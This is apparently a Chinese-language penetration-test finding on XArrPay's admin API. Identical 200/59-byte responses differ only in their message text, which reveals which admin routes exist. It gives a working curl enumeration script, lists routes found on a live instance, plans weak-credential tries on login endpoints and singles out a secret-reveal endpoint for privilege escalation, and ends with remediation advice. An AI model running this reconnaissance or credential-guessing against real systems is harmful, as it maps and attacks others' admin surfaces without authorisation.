# XArrPay /api/admin/* 路由存在性 oracle（恒 200/59B，message 双档）

## 一、两档响应（体积完全相同，只能看文案）

| 请求 | 状态 | 体积 | body |
|---|---|---|---|
| `GET /api/admin/user/list` | 200 | **59B** | `{"code":404,"message":"未找到","data":{},"redirect":""}` |
| `POST /api/admin/option/base` | 200 | **59B** | `{"code":404,"message":"未找到","data":{},"redirect":""}` |
| `POST /api/admin/zz<rand>/x` | 200 | **59B** | `{"code":404,"message":"Not Found","data":{},"redirect":""}` |
| `GET /api/admin/zz<rand>/x` | 200 | **59B** | `{"code":404,"message":"Not Found","data":{},"redirect":""}` |

- **「未找到」** = 请求命中了真实注册的 handler，错误是 **业务代码自己抛的** `code:404`
- **「Not Found」** = 框架级路由兜底，路径**没有**注册

⇒ 状态码、Content-Length、响应头全部一致，**长度判据在这里必然假阴性**；唯一判据是 `message` 字段的字面值。
⇒ 这与常见的「401 vs 404」「403 vs 404」型 oracle 不同：本条连状态码都一样，只靠文案。

## 二、判据粒度是 (path, method) 二元组

同一路径换 HTTP 方法即翻面，这是**决定性证据**（排除随机抖动/缓存/多副本差异）：

| 请求 | message |
|---|---|
| `POST /api/admin/login` | 未找到 ← 注册（只接受 POST） |
| `GET  /api/admin/login` | Not Found |
| `GET  /api/admin/user/list` | 未找到 ← 注册（只接受 GET） |
| `POST /api/admin/user/list` | Not Found |

⇒ 必须对每个候选路径**分别**发 GET 与 POST，否则会把 POST-only 的登录/写操作路由整批漏掉。
⇒ 反过来也可以用来给路由打方法标签：探测到的注册路径天然带上了它的合法方法。

## 三、前置条件

- 零账号、零 Cookie、零 Authorization、零 body（POST 时给 `{}` 与 `Content-Type: application/json` 即可）
- `curl -k --noproxy '*'` **直连**；走本地/平台 mitm 代理会改写响应长度与文案，是最常见的假阴性来源
- 串行、间隔 ≥3s；该面有速率限制，密集请求会退化成统一错误页
- 桌面 UA 即可（无不透明风控，但保持固定 UA 便于比对）

## 四、复现脚本

```bash
#!/usr/bin/env bash
# 用法: bash xarrpay_admin_route_oracle.sh https://<host> [wordlist.txt]
H="${1:?usage: $0 https://<host> [wordlist.txt]}"
LIST="${2:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
DELAY="${DELAY:-3}"

probe() { # $1=method  $2=path  -> 打印 "<TAG> <code> <size>B <method> <path> <msg>"
  local m="$1" p="$2" tmp body
  tmp=$(mktemp)
  if [ "$m" = "POST" ]; then
    curl -sSk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{}' \
         -o "$tmp" -w '%{http_code} %{size_download}' "$H$p" > "$tmp.meta"
  else
    curl -sSk --noproxy '*' -A "$UA" -X GET \
         -o "$tmp" -w '%{http_code} %{size_download}' "$H$p" > "$tmp.meta"
  fi
  body=$(cat "$tmp")
  if grep -q '未找到' "$tmp"; then tag=EXISTS
  elif grep -q 'Not Found' "$tmp"; then tag=MISSING
  else tag=UNKNOWN; fi
  printf '%-8s %sB  %-4s %-40s %s\n' "$tag" "$(cat "$tmp.meta")" "$m" "$p" \
         "$(printf '%s' "$body" | tr -d '\n' | cut -c1-90)"
  rm -f "$tmp" "$tmp.meta"
  sleep "$DELAY"
}

# 0) 两条基线必须先立住，否则后面全部无意义
probe POST "/api/admin/zz$RANDOM/x"     # 期望 MISSING / Not Found
probe GET  "/api/admin/zz$RANDOM/y"     # 期望 MISSING / Not Found

# 1) 候选路径 × 两种方法
if [ -n "$LIST" ] && [ -f "$LIST" ]; then
  while read -r p; do
    [ -z "$p" ] && continue
    case "$p" in /*) ;; *) p="/$p";; esac
    probe GET  "$p"
    probe POST "$p"
  done < "$LIST"
else
  for p in /api/admin/login /api/admin/user/list /api/admin/user/secret/reveal \
           /api/admin/option/base /api/admin/user/login-ticket /api/admin/staff/login-ticket; do
    probe GET  "$p"
    probe POST "$p"
  done
fi
```

## 五、实测落点（该实例剖出的真实路由）

| 路由 | 命中方法 | 语义 |
|---|---|---|
| `/api/admin/login` | POST | 管理端登录 |
| `/api/admin/user/login-ticket` | — | 用户端登录票据 |
| `/api/admin/staff/login-ticket` | — | 员工端登录票据（暗示存在 staff 角色面） |
| `/api/admin/user/secret/reveal` | — | 密钥/2FA 种子直读面（高价值，需会话） |
| `/api/admin/option/base` | POST | 站点基础配置 |

⇒ 后续动作：优先对 `/api/admin/login`、`*/login-ticket` 做**定向**弱凭据验证（遵守预算：≤50 次/入口、≤5 分钟，禁止字典强度验证）；`user/secret/reveal` 一旦拿到任意会话即为最优先的越权读取点。

## 六、边界（重要，别把它说成鉴权绕过）

- 带真实凭据 body 打 `POST /api/admin/login {"username":"admin","password":"admin"}` 仍返回 59B「未找到」
  → **session 中间件挂在 handler 之前**，未登录时不存在任何业务/参数校验分支可达
- 因此本条只证明「路由存在性泄露」，severity=low；它的价值是**给出精准打击面并解释为什么之前的盲打无效**
- 同时也解释了一个常见误判：历史上 `POST /api/admin/login` 返回「未找到」被当成"登录接口不存在"，其实是命中了真实 handler 后被中间件以统一 envelope 挡回

## 七、稳定性与误判排查

- 该实例历史台账（同任务另一次扫描，217 条 GET）中 78 条「未找到」/139 条「Not Found」，与本次逐条一致，**跨天稳定**，不是随机抖动
- 同一路径连发 4 次文案完全一致；建议每次枚举前先用两条随机基线自证当前会话/出口没被降级
- **常见失败原因**
  1. 全部「Not Found」→ 后台前缀不是 `/api/admin`；从商户端 SPA chunk（`/static/js/*`）里找真实前缀
  2. 全部「未找到」→ 大概率命中了前缀级 catch-all 或边缘统一回包；用随机路径做阴性对照，若随机路径也是「未找到」则本判据不成立
  3. 文案变成 HTML / 502 / 403 → 走了代理或触发风控；改 `--noproxy '*'`、降速、换出口
  4. 长度不再是 59B → 该部署加装了字段或改版；重新取基线，判据改成"两档文案是否仍可区分"，不要硬套 59
  5. 只发 GET 就下结论 → POST-only 路由会整批漏掉（本条最容易犯的错）

## 八、修复建议

1. 未认证时对「已注册但无权限」与「不存在」返回**完全一致**的 envelope（同一 code、同一 message、同一长度），路由存在性不应可被差分
2. 认证中间件按前缀统一挂载（`/api/admin/**` 一律先鉴权），而不是逐 handler 自抛 404
3. 统一 200 + 内部 code 的 envelope 设计要避免"业务 code 与框架兜底 code 撞车"——本例两者都是 404，只有文案不同，天然形成 oracle